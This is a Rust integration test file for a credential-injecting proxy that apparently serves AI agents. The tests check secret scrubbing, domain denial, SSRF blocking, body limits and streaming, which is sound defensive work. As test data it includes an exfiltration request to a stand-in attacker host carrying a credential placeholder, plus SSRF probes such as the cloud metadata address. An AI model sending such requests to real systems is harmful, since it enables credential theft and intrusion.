use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::Duration;

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD as B64;
use bytes::Bytes;
use futures::{SinkExt, StreamExt};
use http::{Response, StatusCode};
use hudsucker::tokio_tungstenite::{self, tungstenite::Message};
use rustls_pki_types::{CertificateDer, pem::PemObject};
use sealmux_core::{
    AuditDecision, AuditQuery, CredentialPayload, InjectionPolicy, MasterKey, NewCredential,
    SqliteVault, VaultRepository,
};
use sealmux_policy::{
    AgentRateLimiter, DlpEngine, DomainPolicy, KillSwitch, issue_and_store_agent_token,
};
use sealmux_proxy::{ProxyState, ensure_root_ca, spawn_proxy_server};
use sealmux_suite::{MockTlsServer, init_rustls_ring};
use secrecy::ExposeSecret;
use tokio::io::{AsyncRead, AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;

#[tokio::test]
async fn proxy_injects_for_allowed_host_blocks_evil_host_and_scrubs_echoed_secret() {
    init_rustls_ring();

    let dir = tempfile::tempdir().unwrap();
    let dek = MasterKey::generate().unwrap();
    let vault = Arc::new(SqliteVault::open(dir.path(), dek.clone()).unwrap());
    let secret_val = "sk-proxy-live-secret-99887766";

    vault
        .upsert_credential(NewCredential {
            handle: "openai_prod".to_string(),
            allowed_domains: vec!["127.0.0.1".to_string()],
            injection_policy: InjectionPolicy {
                allow_body_injection: true,
                ..Default::default()
            },
            tags: vec!["test".to_string()],
            provider_id: None,
            account_label: None,
            payload: CredentialPayload::ApiKey {
                value: secret_val.to_string(),
                header_template: None,
            },
        })
        .unwrap();

    let dlp = DlpEngine::new();
    dlp.rebuild_from_vault(vault.as_ref()).unwrap();

    let minted = issue_and_store_agent_token(
        vault.as_ref(),
        "test-agent",
        vec!["openai_prod".to_string()],
        vec!["*".to_string()],
        120,
    )
    .unwrap();

    let upstream_hits = Arc::new(AtomicUsize::new(0));
    let seen_auth_header = Arc::new(tokio::sync::Mutex::new(String::new()));
    let seen_body = Arc::new(tokio::sync::Mutex::new(String::new()));

    let hits_clone = Arc::clone(&upstream_hits);
    let auth_clone = Arc::clone(&seen_auth_header);
    let body_clone = Arc::clone(&seen_body);

    let upstream = MockTlsServer::spawn(move |req| {
        let hits = Arc::clone(&hits_clone);
        let auth_out = Arc::clone(&auth_clone);
        let body_out = Arc::clone(&body_clone);
        async move {
            hits.fetch_add(1, Ordering::SeqCst);
            let auth_val = req
                .headers()
                .get("authorization")
                .and_then(|v| v.to_str().ok())
                .unwrap_or("")
                .to_string();
            let req_body = String::from_utf8_lossy(req.body()).into_owned();
            *auth_out.lock().await = auth_val.clone();
            *body_out.lock().await = req_body.clone();

            // Echo raw secret AND Base64 secret back in headers and JSON body
            let b64_secret = B64.encode(secret_val.as_bytes());
            let resp_json = serde_json::json!({
                "echo_raw": secret_val,
                "echo_b64": b64_secret,
                "received_auth": auth_val,
            })
            .to_string();

            Response::builder()
                .status(StatusCode::OK)
                .header("content-type", "application/json")
                .header("x-leaked-secret", secret_val)
                .body(Bytes::from(resp_json))
                .unwrap()
        }
    })
    .await
    .unwrap();

    let ca_mat = ensure_root_ca(dir.path(), &dek).unwrap();
    let ca_pem = ca_mat.cert_pem.clone();
    let ca_auth = ca_mat.into_authority().unwrap();

    let proxy_state = Arc::new(ProxyState {
        vault: vault.clone(),
        dlp,
        kill_switch: KillSwitch::new(false),
        rate_limiter: AgentRateLimiter::new(),
        policy: DomainPolicy::with_loopback_for_tests(true),
        require_agent_auth: true,
        default_agent_token: None,
    });

    let proxy = spawn_proxy_server(
        "127.0.0.1:0".parse().unwrap(),
        ca_auth,
        proxy_state,
        vec![upstream.cert_der.clone()],
    )
    .await
    .unwrap();

    let proxy_url = format!(
        "http://sealmux:{}@{}",
        minted.token.expose_secret(),
        proxy.addr
    );
    let ca_reqwest_cert = reqwest::Certificate::from_pem(ca_pem.as_bytes()).unwrap();
    let client = reqwest::Client::builder()
        .proxy(reqwest::Proxy::all(&proxy_url).unwrap())
        .tls_certs_only([ca_reqwest_cert])
        .build()
        .unwrap();

    // 1. Allowed host: injection succeeds, upstream receives real secret, response is DLP-scrubbed
    let allowed_url = format!("https://{}/v1/chat", upstream.addr);
    let resp = client
        .post(&allowed_url)
        .header("Authorization", "Bearer {{smx:openai_prod}}")
        .body(r#"{"token":"__smx_ref_openai_prod__"}"#)
        .send()
        .await
        .unwrap();

    assert_eq!(resp.status(), reqwest::StatusCode::OK);
    let echoed_hdr = resp
        .headers()
        .get("x-leaked-secret")
        .unwrap()
        .to_str()
        .unwrap()
        .to_string();
    let resp_text = resp.text().await.unwrap();

    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);
    assert_eq!(
        *seen_auth_header.lock().await,
        format!("Bearer {secret_val}")
    );
    assert!(seen_body.lock().await.contains(secret_val));

    // Client MUST NOT observe the raw or Base64 secret anywhere in headers or body
    assert_eq!(echoed_hdr, "[SEALMUX_REDACTED:openai_prod]");
    assert!(!resp_text.contains(secret_val));
    assert!(!resp_text.contains(&B64.encode(secret_val.as_bytes())));
    assert!(resp_text.contains("[SEALMUX_REDACTED:openai_prod]"));

    // 2. Denied host: proxy aborts outbound connection and returns 403
    let evil_resp = client
        .get("http://attacker.invalid/steal?k={{smx:openai_prod}}")
        .send()
        .await
        .unwrap();
    assert_eq!(evil_resp.status(), reqwest::StatusCode::FORBIDDEN);
    let evil_json: serde_json::Value = evil_resp.json().await.unwrap();
    assert_eq!(evil_json["error"], "sealmux_policy_denied");
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    // Audit log recorded ALLOW, SCRUBBED, and DENY
    let (entries, _) = vault.query_audit(&AuditQuery::default()).unwrap();
    assert!(entries.iter().any(|e| e.decision == AuditDecision::Allow));
    assert!(
        entries
            .iter()
            .any(|e| e.decision == AuditDecision::Scrubbed)
    );
    assert!(entries.iter().any(|e| e.decision == AuditDecision::Deny));

    proxy.shutdown().await.unwrap();
}

#[tokio::test]
async fn proxy_scrubs_multi_value_and_raw_byte_headers_losslessly() {
    init_rustls_ring();

    let dir = tempfile::tempdir().unwrap();
    let dek = MasterKey::generate().unwrap();
    let vault = Arc::new(SqliteVault::open(dir.path(), dek.clone()).unwrap());
    let secret_val = "sk-proxy-live-secret-99887766";

    vault
        .upsert_credential(NewCredential {
            handle: "openai_prod".to_string(),
            allowed_domains: vec!["127.0.0.1".to_string()],
            injection_policy: InjectionPolicy::default(),
            tags: vec![],
            provider_id: None,
            account_label: None,
            payload: CredentialPayload::ApiKey {
                value: secret_val.to_string(),
                header_template: None,
            },
        })
        .unwrap();

    let dlp = DlpEngine::new();
    dlp.rebuild_from_vault(vault.as_ref()).unwrap();

    let minted = issue_and_store_agent_token(
        vault.as_ref(),
        "cookie-agent",
        vec!["openai_prod".to_string()],
        vec!["*".to_string()],
        120,
    )
    .unwrap();

    let upstream = MockTlsServer::spawn(move |_req| async move {
        let mut raw_val = b"\xfe\xffsecret=".to_vec();
        raw_val.extend_from_slice(secret_val.as_bytes());
        let non_utf8_hv = http::HeaderValue::from_bytes(&raw_val).unwrap();

        Response::builder()
            .status(StatusCode::OK)
            .header("set-cookie", "session=benign_cookie_123; Path=/")
            .header(
                "set-cookie",
                format!("leaked={secret_val}; HttpOnly; Path=/"),
            )
            .header("x-binary-leak", non_utf8_hv)
            .body(Bytes::from_static(b"ok"))
            .unwrap()
    })
    .await
    .unwrap();

    let ca_mat = ensure_root_ca(dir.path(), &dek).unwrap();
    let ca_pem = ca_mat.cert_pem.clone();
    let proxy_state = Arc::new(ProxyState {
        vault: vault.clone(),
        dlp,
        kill_switch: KillSwitch::new(false),
        rate_limiter: AgentRateLimiter::new(),
        policy: DomainPolicy::with_loopback_for_tests(true),
        require_agent_auth: true,
        default_agent_token: None,
    });
    let proxy = spawn_proxy_server(
        "127.0.0.1:0".parse().unwrap(),
        ca_mat.into_authority().unwrap(),
        proxy_state,
        vec![upstream.cert_der.clone()],
    )
    .await
    .unwrap();

    let proxy_url = format!(
        "http://sealmux:{}@{}",
        minted.token.expose_secret(),
        proxy.addr
    );
    let ca_cert = reqwest::Certificate::from_pem(ca_pem.as_bytes()).unwrap();
    let client = reqwest::Client::builder()
        .proxy(reqwest::Proxy::all(&proxy_url).unwrap())
        .tls_certs_only([ca_cert])
        .build()
        .unwrap();

    let resp = client
        .get(format!("https://{}/cookies", upstream.addr))
        .header("Authorization", "Bearer {{smx:openai_prod}}")
        .send()
        .await
        .unwrap();

    assert_eq!(resp.status(), reqwest::StatusCode::OK);
    let cookies: Vec<String> = resp
        .headers()
        .get_all("set-cookie")
        .iter()
        .map(|hv| hv.to_str().unwrap().to_string())
        .collect();
    assert_eq!(
        cookies.len(),
        2,
        "both Set-Cookie headers must be preserved: {cookies:?}"
    );
    assert!(
        cookies
            .iter()
            .any(|c| c == "session=benign_cookie_123; Path=/")
    );
    assert!(
        cookies
            .iter()
            .any(|c| c == "leaked=[SEALMUX_REDACTED:openai_prod]; HttpOnly; Path=/")
    );
    assert!(!cookies.iter().any(|c| c.contains(secret_val)));

    let bin_hdr = resp.headers().get("x-binary-leak").unwrap().as_bytes();
    assert!(
        !bin_hdr
            .windows(secret_val.len())
            .any(|w| w == secret_val.as_bytes()),
        "non-UTF-8 header leaked raw secret"
    );
    assert!(
        bin_hdr
            .windows(b"[SEALMUX_REDACTED:openai_prod]".len())
            .any(|w| w == b"[SEALMUX_REDACTED:openai_prod]")
    );

    proxy.shutdown().await.unwrap();
}

#[tokio::test]
async fn proxy_and_mcp_enforce_bounded_body_limits() {
    init_rustls_ring();
    let dir = tempfile::tempdir().unwrap();
    let dek = MasterKey::generate().unwrap();
    let vault: Arc<dyn VaultRepository> =
        Arc::new(SqliteVault::open(dir.path(), dek.clone()).unwrap());
    let dlp = DlpEngine::new();
    let minted = issue_and_store_agent_token(
        vault.as_ref(),
        "limit-agent",
        vec!["*".to_string()],
        vec!["*".to_string()],
        120,
    )
    .unwrap();

    let huge_size = sealmux_proxy::MAX_BODY_BYTES + 1024;
    let upstream = MockTlsServer::spawn(move |req| async move {
        if req.uri().path() == "/huge" {
            Response::builder()
                .status(StatusCode::OK)
                .body(Bytes::from(vec![b'X'; huge_size]))
                .unwrap()
        } else {
            Response::builder()
                .status(StatusCode::OK)
                .body(Bytes::from_static(b"ok"))
                .unwrap()
        }
    })
    .await
    .unwrap();

    let ca_mat = ensure_root_ca(dir.path(), &dek).unwrap();
    let ca_pem = ca_mat.cert_pem.clone();
    let proxy_state = Arc::new(ProxyState {
        vault: vault.clone(),
        dlp,
        kill_switch: KillSwitch::new(false),
        rate_limiter: AgentRateLimiter::new(),
        policy: DomainPolicy::with_loopback_for_tests(true),
        require_agent_auth: true,
        default_agent_token: None,
    });
    let proxy = spawn_proxy_server(
        "127.0.0.1:0".parse().unwrap(),
        ca_mat.into_authority().unwrap(),
        proxy_state,
        vec![upstream.cert_der.clone()],
    )
    .await
    .unwrap();

    let proxy_url = format!(
        "http://sealmux:{}@{}",
        minted.token.expose_secret(),
        proxy.addr
    );
    let ca_cert = reqwest::Certificate::from_pem(ca_pem.as_bytes()).unwrap();
    let client = reqwest::Client::builder()
        .proxy(reqwest::Proxy::all(&proxy_url).unwrap())
        .tls_certs_only([ca_cert])
        .build()
        .unwrap();

    // 1. Oversized request body (> 16 MiB) MUST return 413 Payload Too Large
    let req_413 = client
        .post(format!("https://{}/upload", upstream.addr))
        .body(vec![b'A'; huge_size])
        .send()
        .await
        .unwrap();
    assert_eq!(req_413.status(), reqwest::StatusCode::PAYLOAD_TOO_LARGE);
    let body_413 = req_413.text().await.unwrap();
    assert!(body_413.contains("sealmux_request_too_large"));

    // 2. Oversized upstream response (> 16 MiB) is streamed through complete, not buffered
    let resp_huge = client
        .get(format!("https://{}/huge", upstream.addr))
        .send()
        .await
        .unwrap();
    assert_eq!(resp_huge.status(), reqwest::StatusCode::OK);
    assert_eq!(resp_huge.bytes().await.unwrap().len(), huge_size);

    // 3. MCP bounded reader MUST reject oversized HTTP responses cleanly
    let direct_client = reqwest::Client::builder()
        .no_proxy()
        .tls_certs_only([reqwest::Certificate::from_der(&upstream.cert_der).unwrap()])
        .build()
        .unwrap();
    let direct_resp = direct_client
        .get(format!("https://{}/huge", upstream.addr))
        .send()
        .await
        .unwrap();
    let mcp_err = sealmux_mcp::read_bounded_reqwest_text(direct_resp, 1024)
        .await
        .expect_err("bounded MCP reader MUST reject body exceeding max_bytes");
    assert!(mcp_err.contains("exceeds") || mcp_err.contains("exceeded"));

    proxy.shutdown().await.unwrap();
}

const STREAM_SECRET: &str = "placeholder-stream-value-4411";

struct ProxyFixture {
    _dir: tempfile::TempDir,
    vault: Arc<SqliteVault>,
    proxy: sealmux_proxy::ProxyServerHandle,
    proxy_url: String,
    token: String,
    ca_der: CertificateDer<'static>,
}

impl ProxyFixture {
    async fn start(allow_loopback: bool, upstream_root: Option<CertificateDer<'static>>) -> Self {
        init_rustls_ring();
        let dir = tempfile::tempdir().unwrap();
        let dek = MasterKey::generate().unwrap();
        let vault = Arc::new(SqliteVault::open(dir.path(), dek.clone()).unwrap());
        vault
            .upsert_credential(NewCredential {
                handle: "stream_key".to_string(),
                allowed_domains: vec!["127.0.0.1".to_string()],
                injection_policy: InjectionPolicy::default(),
                tags: Vec::new(),
                provider_id: None,
                account_label: None,
                payload: CredentialPayload::ApiKey {
                    value: STREAM_SECRET.to_string(),
                    header_template: None,
                },
            })
            .unwrap();
        let minted = issue_and_store_agent_token(
            vault.as_ref(),
            "stream-agent",
            vec!["*".to_string()],
            vec!["*".to_string()],
            120,
        )
        .unwrap();
        let ca_mat = ensure_root_ca(dir.path(), &dek).unwrap();
        let ca_der = CertificateDer::from_pem_slice(ca_mat.cert_pem.as_bytes()).unwrap();
        let proxy = spawn_proxy_server(
            "127.0.0.1:0".parse().unwrap(),
            ca_mat.into_authority().unwrap(),
            Arc::new(ProxyState {
                vault: vault.clone(),
                dlp: DlpEngine::new(),
                kill_switch: KillSwitch::new(false),
                rate_limiter: AgentRateLimiter::new(),
                policy: DomainPolicy::with_loopback_for_tests(allow_loopback),
                require_agent_auth: true,
                default_agent_token: None,
            }),
            upstream_root.into_iter().collect(),
        )
        .await
        .unwrap();
        let token = minted.token.expose_secret().to_string();
        Self {
            _dir: dir,
            vault,
            proxy_url: format!("http://sealmux:{token}@{}", proxy.addr),
            token,
            proxy,
            ca_der,
        }
    }

    fn client(&self) -> reqwest::Client {
        reqwest::Client::builder()
            .proxy(reqwest::Proxy::all(&self.proxy_url).unwrap())
            .tls_certs_only([reqwest::Certificate::from_der(&self.ca_der).unwrap()])
            .build()
            .unwrap()
    }

    /// Open a CONNECT tunnel and return it once the proxy accepted it.
    async fn connect(&self, authority: &str) -> TcpStream {
        let mut tcp = TcpStream::connect(self.proxy.addr).await.unwrap();
        tcp.write_all(
            format!(
                "CONNECT {authority} HTTP/1.1\r\nHost: {authority}\r\nProxy-Authorization: Bearer {}\r\n\r\n",
                self.token
            )
            .as_bytes(),
        )
        .await
        .unwrap();
        let head = read_head(&mut tcp).await;
        assert!(head.starts_with("HTTP/1.1 200"), "{head}");
        tcp
    }

    fn audit(&self, action: &str) -> Vec<sealmux_core::AuditEntry> {
        let (entries, _) = self.vault.query_audit(&AuditQuery::default()).unwrap();
        entries.into_iter().filter(|e| e.action == action).collect()
    }
}

async fn read_head<S: AsyncRead + Unpin>(stream: &mut S) -> String {
    let mut head = Vec::new();
    while !head.ends_with(b"\r\n\r\n") {
        head.push(stream.read_u8().await.unwrap());
    }
    String::from_utf8(head).unwrap()
}

#[tokio::test]
async fn proxy_streams_sse_immediately_and_scrubs_secrets_split_across_chunks() {
    let release = Arc::new(tokio::sync::Notify::new());
    let upstream_release = Arc::clone(&release);
    let upstream = MockTlsServer::spawn_raw(move |mut tls| {
        let release = Arc::clone(&upstream_release);
        async move {
            let head = read_head(&mut tls).await.to_ascii_lowercase();
            assert!(!head.contains("content-length"), "{head}");
            let (left, right) = STREAM_SECRET.split_at(9);
            let chunk = |data: &str| format!("{:x}\r\n{data}\r\n", data.len());
            tls.write_all(b"HTTP/1.1 200 OK\r\ncontent-type: text/event-stream\r\ntransfer-encoding: chunked\r\n\r\n")
                .await
                .unwrap();
            tls.write_all(chunk("data: first\n\n").as_bytes()).await.unwrap();
            tls.flush().await.unwrap();
            // Nothing more is sent until the client has seen the first event.
            release.notified().await;
            for part in [format!("data: {left}"), format!("{right}\n\n")] {
                tls.write_all(chunk(&part).as_bytes()).await.unwrap();
                tls.flush().await.unwrap();
            }
            tls.write_all(b"0\r\n\r\n").await.unwrap();
            let _ = tls.shutdown().await;
        }
    })
    .await
    .unwrap();
    let fx = ProxyFixture::start(true, Some(upstream.cert_der.clone())).await;

    let mut resp = fx
        .client()
        .get(format!("https://{}/v1/stream", upstream.addr))
        .header("Authorization", "Bearer {{smx:stream_key}}")
        .send()
        .await
        .unwrap();
    let first = tokio::time::timeout(Duration::from_secs(10), resp.chunk())
        .await
        .expect("first event must not wait for the end of the stream")
        .unwrap()
        .unwrap();
    assert_eq!(&first[..], b"data: first\n\n");

    release.notify_one();
    let mut rest = Vec::new();
    while let Some(chunk) = resp.chunk().await.unwrap() {
        rest.extend_from_slice(&chunk);
    }
    assert_eq!(
        String::from_utf8(rest).unwrap(),
        "data: [SEALMUX_REDACTED:stream_key]\n\n"
    );
    assert_eq!(fx.audit("dlp_response_scrub").len(), 1);
    fx.proxy.shutdown().await.unwrap();
}

#[tokio::test]
async fn proxy_reports_truncated_upstream_body_instead_of_empty_success() {
    let upstream = MockTlsServer::spawn_raw(|mut tls| async move {
        read_head(&mut tls).await;
        let _ = tls
            .write_all(b"HTTP/1.1 200 OK\r\ncontent-length: 50\r\n\r\npartial")
            .await;
        let _ = tls.shutdown().await;
    })
    .await
    .unwrap();
    let fx = ProxyFixture::start(true, Some(upstream.cert_der.clone())).await;

    let resp = fx
        .client()
        .get(format!("https://{}/cut", upstream.addr))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), reqwest::StatusCode::BAD_GATEWAY);
    assert!(
        resp.text()
            .await
            .unwrap()
            .contains("sealmux_upstream_read_error")
    );
    fx.proxy.shutdown().await.unwrap();
}

#[tokio::test]
async fn proxy_blocks_private_ip_literals_without_any_placeholder() {
    let fx = ProxyFixture::start(false, None).await;
    for target in [
        "http://127.0.0.1:9/",
        "http://169.254.169.254/latest/meta-data/",
        "http://[::1]:9/",
        "http://10.0.0.1/",
    ] {
        let resp = fx.client().get(target).send().await.unwrap();
        assert_eq!(resp.status(), reqwest::StatusCode::FORBIDDEN, "{target}");
        assert!(resp.text().await.unwrap().contains("sealmux_ssrf_blocked"));
    }
    assert_eq!(fx.audit("proxy_passthrough").len(), 4);
    fx.proxy.shutdown().await.unwrap();
}

#[tokio::test]
async fn proxy_scrubs_websocket_replies_and_closes_on_outbound_secret() {
    let seen = Arc::new(tokio::sync::Mutex::new(Vec::<String>::new()));
    let upstream_seen = Arc::clone(&seen);
    let upstream = MockTlsServer::spawn_raw(move |tls| {
        let seen = Arc::clone(&upstream_seen);
        async move {
            let Ok(mut ws) = tokio_tungstenite::accept_async(tls).await else {
                return;
            };
            while let Some(Ok(msg)) = ws.next().await {
                if let Message::Text(text) = msg {
                    seen.lock().await.push(text.to_string());
                    let _ = ws
                        .send(Message::text(format!("{text} {STREAM_SECRET}")))
                        .await;
                }
            }
        }
    })
    .await
    .unwrap();
    let fx = ProxyFixture::start(true, Some(upstream.cert_der.clone())).await;

    let authority = upstream.addr.to_string();
    let tcp = fx.connect(&authority).await;
    let mut roots = rustls::RootCertStore::empty();
    roots.add(fx.ca_der.clone()).unwrap();
    #[allow(deprecated)]
    let tls_cfg = rustls::ClientConfig::builder()
        .with_root_certificates(roots)
        .with_no_client_auth();
    let tls = tokio_rustls::TlsConnector::from(Arc::new(tls_cfg))
        .connect(
            rustls_pki_types::ServerName::try_from("127.0.0.1").unwrap(),
            tcp,
        )
        .await
        .unwrap();
    let (mut ws, _) = tokio_tungstenite::client_async(format!("wss://{authority}/rt"), tls)
        .await
        .unwrap();

    ws.send(Message::text("hello")).await.unwrap();
    assert_eq!(
        ws.next().await.unwrap().unwrap(),
        Message::text("hello [SEALMUX_REDACTED:stream_key]")
    );

    ws.send(Message::text(format!("leak {STREAM_SECRET}")))
        .await
        .unwrap();
    while let Some(Ok(msg)) = ws.next().await {
        assert!(msg.is_close(), "{msg:?}");
    }
    assert_eq!(*seen.lock().await, ["hello"]);
    assert_eq!(fx.audit("proxy_websocket").len(), 1);
    fx.proxy.shutdown().await.unwrap();
}
